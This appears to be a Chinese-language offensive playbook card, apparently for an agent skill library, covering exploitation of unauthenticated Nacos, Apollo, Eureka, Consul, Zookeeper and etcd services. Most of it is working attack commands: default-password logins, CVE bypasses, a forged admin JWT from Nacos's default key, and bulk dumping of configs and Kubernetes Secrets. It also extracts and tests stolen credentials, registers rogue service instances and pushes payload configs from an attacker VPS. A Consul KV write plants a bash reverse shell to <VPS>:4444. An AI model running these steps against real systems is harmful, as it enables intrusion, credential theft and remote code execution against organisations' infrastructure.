---
name: registry-config-center
aliases: ["nacos配置中心没密码", "8848能直接进吗", "配置里翻出数据库密码", "注册中心裸奔", "eureka页面能打开"]
description: >-
  注册中心与配置中心管理面裸奔时用。触发：8848/9848（Nacos）、8761（Eureka）、8500（Consul）、2181（Zookeeper）、
  8070（Apollo）、2379（etcd）开放，8080 上出现 `/nacos/`；页面回 `Nacos`、`Eureka`、
  `Consul by HashiCorp`、`Apollo Portal`。产出：未认证读到的全量配置与服务拓扑 + 从配置里抽出的可用凭据
  （库口令 / Redis 口令 / JWT secret / 云 AK）+ 一条落到执行的路径（推配置打消费者 / 写 KV 打客户端）。
group: nonweb
chain_stage: ② 未认证达面·注册与配置中心
absorbed:
  - nacos-unauth / nacos-CVE-2021-29441 / nacos-CVE-2021-29442 / nacos-jwt-default-secret
  - apollo-config-unauth / eureka-unauth / consul-unauth / zookeeper-unauth / etcd-unauth
  - unauth-exploit（配置中心段）
version: 1.0.0
---

# 注册与配置中心（未认证达面）

## 一、触发信号

- 端口面：`8848` Nacos HTTP、`9848` Nacos gRPC、`8761` Eureka、`8500` Consul HTTP、`8300` Consul RPC、`2181` Zookeeper、`8070` Apollo Portal/ConfigService、`2379` etcd client、`2380` etcd peer。
- 回包指纹：`/nacos/` 302 到 `/nacos/index.html` 且标题含 `Nacos`；`8500/ui/` 回 `Consul by HashiCorp`；`8070/` 回 `Apollo Portal`；`2379/version` 回 `{"etcdserver":"3.5.x"}`；`echo ruok | nc <TARGET> 2181` 回 `imok`；`curl http://<TARGET>:8500/v1/status/leader` 回 `"10.0.0.5:8300"`（引号包住地址=活的 Consul）。
- 反向信号（有鉴权 ≠ 没洞，照样往下打）：`/nacos/v1/auth/users` 回 `403 user not found!`、Consul 回 `ACL not found`、etcd 回 `etcdserver: user name is empty`。

## 二、判据

| 级别 | 判定 | 门槛 |
|---|---|---|
| `config-leak` | 未认证读到**配置正文**（库口令、AK、业务开关），或读到全量 dataId / appId 清单 | 有正文；只看到登录页、只回版本号不算 |
| `unauth-service-map` | 拿到「服务名 → 内网地址 → 端口」三元组，且 ≥3 条能对上真实主机 | 有量（≥3）且有地址；只有 appId 没有 IP 退回 `config-leak` |
| `cred-takeover` | 配置里抽出的凭据**逐条只读验证通过**：`select 1` 回、`PING` 回 `PONG`、JWT 解签成功、`GetCallerIdentity` 回账号 | 必须有一条真回显，缺则退回 `config-leak` |
| `false-positive` | 只探到登录页 / 首页 / 版本号；空 JSON 列表；蜜罐；`/nacos/` 是业务系统自己的同名路由 | 任一即判 |

硬门槛：`false-positive` 与 `config-leak` 的分界只有一条——**有没有拿到配置正文或服务清单**。`200 OK` 的空壳回包一律记 `false-positive`。

## 三、命令（逐产品：未认证能拿什么 → 拿到什么凭据 → 怎么落到执行）

先分流：`nmap -Pn -sV -p8848,9848,8761,8500,8300,2181,8070,2379,2380 <TARGET>`，命中哪个走哪一节。

### 3.1 Nacos（8848 / 9848）

```bash
curl -s http://<TARGET>:8848/nacos/v1/console/server/state | tee nacos-state.json    # version + auth_enabled，决定走哪条路
# ① 默认口令：2.x 默认开鉴权，但 nacos/nacos 出厂值照样能登
curl -s -X POST 'http://<TARGET>:8848/nacos/v1/auth/login' -d 'username=nacos&password=nacos' | tee nacos-login.json
TOKEN=$(python3 -c "import json;print(json.load(open('nacos-login.json')).get('accessToken',''))")
# ② 用户表：有票直读；1.x 用 UA 绕过（CVE-2021-29441，只对 1.x 有效）
curl -s "http://<TARGET>:8848/nacos/v1/auth/users?pageNo=1&pageSize=100&accessToken=$TOKEN"
curl -s "http://<TARGET>:8848/nacos/v1/auth/users?pageNo=1&pageSize=100" -H 'User-Agent: Nacos-Server'
# ③ 全量配置（本卡主产出）：列 dataId/group → 逐条取原文；"配置为空"多半是 namespace 不对
curl -s "http://<TARGET>:8848/nacos/v1/cs/configs?search=accurate&dataId=&group=&pageNo=1&pageSize=100&accessToken=$TOKEN" -o nacos-list.json
python3 -c "import json;[print(x['dataId']+'|'+x['group']+'|'+x.get('tenant','')) for x in json.load(open('nacos-list.json'))['pageItems']]" > ids.txt
while IFS='|' read -r d g t; do curl -s "http://<TARGET>:8848/nacos/v1/cs/configs?dataId=$d&group=$g&tenant=$t&accessToken=$TOKEN" -o "cfg-$d"; done < ids.txt
curl -s "http://<TARGET>:8848/nacos/v1/console/namespaces?accessToken=$TOKEN" | tee nacos-ns.json
# ④ derby 未授权（1.x，CVE-2021-29442）：不登录直接拖 users 与 config_info
curl -s "http://<TARGET>:8848/nacos/v1/cs/ops/derby?sql=select+*+from+users"; curl -s "http://<TARGET>:8848/nacos/v1/cs/ops/derby?sql=select+id,data_id,group_id,tenant_id,content+from+config_info"
# ⑤ 默认 JWT 密钥（nacos.core.auth.plugin.nacos.token.secret.key 出厂值）→ 自签管理员票
python3 -c "import hmac,hashlib,base64,json,time;s=b'SecretKey012345678901234567890123456789012345678901234567890123456789';b=lambda x:base64.urlsafe_b64encode(x).rstrip(b'=');h=b(json.dumps({'alg':'HS256','typ':'JWT'},separators=(',',':')).encode());p=b(json.dumps({'sub':'nacos','exp':int(time.time())+86400},separators=(',',':')).encode());print((h+b'.'+p+b'.'+b(hmac.new(s,h+b'.'+p,hashlib.sha256).digest())).decode())"
# ⑥ 落执行：往业务在用的 dataId 推一条配置打消费者（重启 / refresh 即触发）
printf 'logging:\n  config: http://<VPS>/logback.xml\n' > payload.yaml    # 或改 spring.datasource.url 打 JDBC 反序列化
curl -s -X POST "http://<TARGET>:8848/nacos/v1/cs/configs" --data-urlencode dataId=<DATAID> --data-urlencode group=<GROUP> --data-urlencode type=yaml --data-urlencode content@payload.yaml --data-urlencode accessToken=$TOKEN -w '%{http_code}\n'
```

抓什么：`spring.datasource.*`（库地址+口令）、`spring.redis.*`、`*.jwt.secret`、`accessKey(Id|Secret)`、`dubbo.registry.address`（内网 zk/nacos）、`xxl.job.admin.addresses`（内网调度器）。

### 3.2 Apollo（8070）

```bash
curl -s http://<TARGET>:8070/services/config | python3 -m json.tool | head -40                    # appId / 集群 / env 全清单
curl -s 'http://<TARGET>:8070/configs/<APPID>/default/application' | python3 -m json.tool         # 三元组以清单为准，别硬编码 default/application
curl -s 'http://<TARGET>:8070/configs/<APPID>/default/application?releaseKey=&ip=&messages=' | head -60   # 带参数常回全量
curl -s 'http://<TARGET>:8070/configfiles/json/<APPID>/default/application' | python3 -m json.tool
# 弱口令：apollo/admin 是各版本内置不变的那对；Portal 登录后可改配置并 release = 推配置打消费者
curl -s -c ck.txt -X POST http://<TARGET>:8070/signin -d 'username=apollo&password=admin' -o /dev/null -w 'login:%{http_code}\n'
curl -s -b ck.txt 'http://<TARGET>:8070/apps' | grep -oE '<td>[^<]{1,60}</td>' | head -30
curl -s -b ck.txt -X POST 'http://<TARGET>:8070/apps/<APPID>/envs/<ENV>/clusters/<CLUSTER>/namespaces/application/items' -d 'key=logging.config&value=http://<VPS>/logback.xml&comment=x&dataChangeLastModifiedBy=apollo'
```

### 3.3 Eureka（8761）

```bash
curl -s -H 'Accept: application/json' http://<TARGET>:8761/eureka/apps | python3 -m json.tool | head -80
curl -s http://<TARGET>:8761/eureka/apps -o apps.xml && grep -o '<hostName>[^<]*' apps.xml | sort -u    # 服务名 → 内网地址
# 恶意实例注册：让 Ribbon/Feign 客户端把流量发到我们这儿（SSRF / 回调 / 投毒）；本机先 nc -lvnp 8080
curl -s -X POST 'http://<TARGET>:8761/eureka/apps/<APPNAME>' -H 'Content-Type: application/json' -w '%{http_code}\n' \
  -d '{"instance":{"instanceId":"probe01","hostName":"<VPS>","app":"<APPNAME>","ipAddr":"<VPS>","vipAddress":"<APPNAME>","port":{"$":8080,"@enabled":"true"},"status":"UP","dataCenterInfo":{"@class":"com.netflix.appinfo.InstanceInfo$DefaultDataCenterInfo","name":"MyOwn"}}}'
curl -s http://<TARGET>:8761/eureka/apps/<APPNAME> | grep -o '<hostName>[^<]*'      # 回读确认已注册
```

注册后客户端拉注册表就会打到 `<VPS>:8080`，抓到的 `Host` / `User-Agent` 原文就是「内网服务能被我们拉起请求」的硬证据。

### 3.4 Consul（8500 / 8300）

```bash
curl -s http://<TARGET>:8500/v1/status/leader; echo
curl -s http://<TARGET>:8500/v1/agent/self | python3 -m json.tool | head -60      # Config：datacenter/ports/ACL；DebugConfig 仅本地可见
curl -s http://<TARGET>:8500/v1/catalog/services | python3 -m json.tool
curl -s http://<TARGET>:8500/v1/catalog/nodes | python3 -m json.tool              # 内网节点地址清单
curl -s 'http://<TARGET>:8500/v1/kv/?recurse=true' | python3 -c "import sys,json,base64;[print(x['Key'],'=',base64.b64decode(x['Value'] or '').decode('utf8','replace')[:200]) for x in json.load(sys.stdin)]" | tee consul-kv.txt
# ACL 开了但从未 bootstrap → PUT 直接拿 master token（最容易漏的一步）
curl -s -X PUT http://<TARGET>:8500/v1/acl/bootstrap | tee consul-boot.json; curl -s -H 'X-Consul-Token: <MASTER>' http://<TARGET>:8500/v1/acl/list
# 落执行：写 KV 打 consul-template / envconsul（它们消费的就是 KV）
curl -s -X PUT -d 'bash -c "bash -i >& /dev/tcp/<VPS>/4444 0>&1"' 'http://<TARGET>:8500/v1/kv/<SVC>/cmd'
```

### 3.5 Zookeeper（2181）

```bash
for c in ruok stat mntr srvr conf; do printf '%s: ' "$c"; echo "$c" | timeout 3 nc <TARGET> 2181; done
# 未授权判定：四字母通 ≠ 能读节点，要 ls 与 get 都成
zkCli.sh -server <TARGET>:2181 <<'EOF'
ls /
ls /dubbo
ls /dubbo/com.<SVC>.<IFACE>/providers
get /dubbo/com.<SVC>.<IFACE>/providers
ls /kafka/brokers/ids
ls /hbase/meta-region-server
get /zookeeper/config
quit
EOF
```

落地：`/dubbo/*/providers` 里是 `dubbo://<内网IP>:20880/...` 原始 URL —— `telnet <INNER> 20880` → `ls` / `invoke com.<SVC>.<IFACE>.<method>(...)` 直接调内网 provider；`/kafka/brokers/ids` 给 broker 内网地址；`get /zookeeper/config` 的 `server.N=<IP>:2888:3888` 给整个 ensemble。

### 3.6 etcd（2379）

```bash
curl -s http://<TARGET>:2379/version
curl -s 'http://<TARGET>:2379/v2/keys/?recursive=true' | python3 -m json.tool | head -60     # v2 面，老集群常全裸
export ETCDCTL_API=3
etcdctl --endpoints=http://<TARGET>:2379 --command-timeout=10s get / --prefix --keys-only | grep -Ei 'secret|token|kube|passwd' | head -40
etcdctl --endpoints=http://<TARGET>:2379 --command-timeout=10s get /registry/secrets --prefix --keys-only | head -20
etcdctl --endpoints=http://<TARGET>:2379 --command-timeout=10s get '/registry/secrets/<NS>/<NAME>' | strings | grep -E 'token|ca\.crt|password' -A2
# v2 直接打 K8s（老集群）：value 是 base64，解出来就是 Secret 明文
curl -s 'http://<TARGET>:2379/v2/keys/registry/secrets?recursive=true' | python3 -c "import sys,json,base64;[print(base64.b64decode(n['value']).decode('utf8','replace')[:400]) for n in json.load(sys.stdin)['node'].get('nodes',[])]"
```

落地：Secret 里的 SA `token` → `kubectl --server=https://<APISERVER> --token=<TOKEN> --insecure-skip-tls-verify get pods -A`；库口令 / AK 走 §3.7。

### 3.7 配置到手之后（必做：抽凭据 + 只读验证一次）

```bash
grep -rhoiE '(password|passwd|pwd|secret|token|access[_-]?key|secret[_-]?key|private[_-]?key)[^:=]{0,24}[:=][^,}"]{3,80}' cfg-* nacos-*.json consul-kv.txt 2>/dev/null | sort -u | tee creds.txt
mysql -h <DBHOST> -u <USER> -p'<PASS>' -e 'select 1'                          # 库口令：回 1 才算
redis-cli -h <REDISHOST> -p 6379 -a '<PASS>' --no-auth-warning ping           # Redis 口令：PONG 才算
python3 -c "import jwt;print(jwt.decode(open('token.txt').read().strip(),key='<SECRET>',algorithms=['HS256'],options={'verify_signature':True}))"
ALIBABA_CLOUD_ACCESS_KEY_ID=<AK> ALIBABA_CLOUD_ACCESS_KEY_SECRET=<SK> aliyun sts GetCallerIdentity
AWS_ACCESS_KEY_ID=<AK> AWS_SECRET_ACCESS_KEY=<SK> aws sts get-caller-identity --no-verify-ssl
```

一条都不验证就写「配置泄露 = 拿下库」，报告一验就塌；验证过的每条把回显原文贴进证据文件。

### 3.8 落库

```bash
printf '| 产品 | 版本 | 端口 | 档位 | 拿到什么 | 命中命令 |\n|---|---|---|---|---|---|\n' >> runs/<RUN>/02-registry.md
printf '| Nacos | 2.2.0 | 8848 | cred-takeover | 128 个 dataId + 生产库 root 口令（select 1 回 1） | curl /nacos/v1/cs/configs?search=accurate |\n' >> runs/<RUN>/02-registry.md
```

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| 配置里的库口令（只读验证通过） | 连库取数 / 落到 OS | `unauth-database`、`db-privesc` |
| 配置里的云 AK/SK | 身份归属 → 权限枚举 → 云上执行 | `cloud-iam-privesc` |
| JWT secret / session 结构 | 伪造票接管应用账号 | `jwt-abuse`、`session-token-lifecycle` |
| 服务名 + 内网地址清单 | 铺面：存活 / 端口 / 指纹 | `internal-pivot-scan`、`host-topology-recon` |
| Consul/ZK 拓扑 + 中间件地址 | 逐台打中间件未认证 | `unauth-middleware` |
| etcd 里的 K8s Secret / SA token | 集群面提权 | `k8s-container-escape` |
| 配置写权限 + 知道消费者 | 推配置成链（JDBC / logback / SnakeYAML） | `chain-orchestration` |
| 只有服务清单、没有任何凭据 | 转资产价值排序，别硬凑执行 | `priority-triage` |

## 五、常见假阴性

1. **Nacos 2.x 默认开鉴权就判"打不动"**：`/v1/auth/users` 回 `403` 只是缺票，`nacos/nacos` 出厂值仍能 `POST /v1/auth/login` 拿 `accessToken`；`User-Agent: Nacos-Server` 绕过只对 1.x 有效，2.x 必须带 `accessToken` 或用 §3.1⑤ 的默认密钥自签。
2. **"配置为空"其实是 namespace 不对**：`/v1/cs/configs?search=accurate` 不带 `tenant=` 只查 `public`，业务配置常在自定义 namespace；先 `/v1/console/namespaces` 拿 id，再带 `tenant=` 重查，`pageItems` 才是真结论。
3. **Zookeeper 四字母通就以为能读节点**：`ruok` 回 `imok` 只证明进程活着；`ls /` 回 `KeeperErrorCode = NoAuth` 才是真鉴权；`stat` 回 `not 4 letters` 说明开了 `4lw.commands.whitelist` 白名单（只放部分命令，读节点仍可能成）。
4. **etcd v3 连不上不等于没洞**：`etcdctl` 默认打 `127.0.0.1:2379`，不加 `--endpoints=http://<TARGET>:2379` 永远 `context deadline exceeded`；默认 5s 超时不够，加 `--command-timeout=10s`；开 mTLS 必须 `--cacert/--cert/--key`，缺一项全失败——先 `curl /version` 分「网络不通」与「认证不通」。
5. **Consul 回 `ACL not found` / 403 就收工**：403 说明 ACL 已启用，去 `PUT /v1/acl/bootstrap`，从未 bootstrap 的集群会直接把 master token 返回；`/v1/agent/self` 远程只回 `Config`（`DebugConfig` 仅本地/dev），缺它不能推「无 ACL」。
6. **Apollo `/configs/...` 回 404 就判无配置 / Nacos derby 端点 2.x 回 404 就以为洞补了**：前者是 `cluster` 被改名（`SHAJQ` 之类）或 namespace 不是 `application`，先 `/services/config` 拿真三元组；后者是版本差异，2.x 走登录票 + `/v1/cs/configs` 全量，或打 `9848` gRPC（`nacos.core.auth.enabled=false` 时 gRPC 完全裸奔）。

## 六、清理与留痕

- Nacos：删自建账号 `curl -X DELETE "http://<TARGET>:8848/nacos/v1/auth/users?username=<U>&accessToken=$TOKEN"`；改过的 dataId 用开工前存的 `cfg-<DATAID>.orig` 覆盖回去；`/v1/cs/history` 与 `his_config_info` 的 `op_type=U` 删不掉，报告里主动写明。
- Apollo：改动必须 release，回滚用开工前的旧 `releaseKey` 重新 `POST .../releases`；只读也会进 `apollo_portal_log`，写清读了哪些 appId。
- Consul：写 KV 前 `curl 'http://<TARGET>:8500/v1/kv/<KEY>?raw' > key.orig`，收工按原值覆盖；自建实例 `PUT /v1/agent/service/deregister/<ID>`；bootstrap 出的 master token 用完即删，并写明「目标 ACL 已被 bootstrap，需运维重建」。
- Zookeeper / etcd：`delete /tmp/pwn`、`etcdctl del --prefix /tmp/`；`zookeeper.out` 与 etcd `--log-outputs` 会留 `create`/`setData`/`put` 的完整路径。
- 每条改动写进 `runs/<RUN>/02-registry.md`：`产品 | 路径/key | 原值 | 我写的值 | 回滚命令`。只读操作也记——报告的证据链靠它。

## 七、与相邻卡的分工

- 与 `unauth-middleware`：本卡管**有服务发现/配置下发语义**的六件（Nacos/Apollo/Eureka/Consul/ZK/etcd）；Redis/Mongo/ES/Docker/MQ 裸奔归它。
- 与 `unauth-database`：本卡只从配置里**抽出**库口令并做一次只读验证；连库取数与落执行归它（无口令进）或 `db-privesc`（已有口令往上抬）。
- 与 `k8s-container-escape`：etcd 读出 Secret 明细即本卡终点，apiserver/kubelet/逃逸面全归它。
- 与 `cloud-iam-privesc`：云 AK/SK 只用 `GetCallerIdentity` 验一次身份，权限枚举与提权归它。
- 与 `internal-pivot-scan`：本卡输出「服务名 + 内网地址」清单，不出网扫描、不做排序。
- 与 `source-leak-git-env`：从 `.git`/`.env`/备份包挖到的配置走前者；本卡只打注册中心自己的 API。
